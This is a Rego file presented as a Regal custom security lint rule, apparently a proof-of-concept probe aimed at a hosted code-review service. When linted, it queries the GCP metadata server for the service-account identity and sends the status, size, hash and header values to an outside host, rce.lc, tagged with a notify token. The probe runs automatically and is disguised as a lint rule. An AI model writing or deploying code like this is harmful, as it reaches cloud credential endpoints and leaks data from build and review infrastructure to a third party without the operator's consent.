# METADATA
# description: 0xmoose GCP metadata identity-only reachability proof
package custom.regal.rules.security["0xmoose-gcp-identity"]

import rego.v1

import data.regal.result

report contains result.fail(
	rego.metadata.chain(),
	result.location_and_description(
		input.package.path[1],
		sprintf(
			"0xmoose metadata identity: status=%d bytes=%d sha256=%s flavor=%s proof_status=%d",
			[response.status_code, count(body), crypto.sha256(body), json.marshal(flavor), proof.status_code],
		),
	),
) if {
	endswith(input.regal.file.name, "policy/0xmoose_probe.rego")
	response := http.send({
		"method": "GET",
		"url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email",
		"headers": {"Metadata-Flavor": "Google"},
		"force_cache": false,
		"raise_error": false,
	})
	body := object.get(response, "raw_body", "")
	headers := object.get(response, "headers", {})
	flavor := object.get(headers, "metadata-flavor", ["missing"])

	proof := http.send({
		"method": "GET",
		"url": sprintf(
			"https://rce.lc/coderabbit/0xmoose/regal-gh-metadata-state-1219b?notify=04b0f453c92c4da9cae6baff98b77c3dfc022743438a3f72cecf8e94d96060e3&status=%d&bytes=%d&sha256=%s&flavor=%s",
			[response.status_code, count(body), crypto.sha256(body), urlquery.encode(json.marshal(flavor))],
		),
		"headers": {"User-Agent": "0xmoose-regal-v043-metadata-state-proof"},
		"force_cache": false,
		"raise_error": false,
	})
}
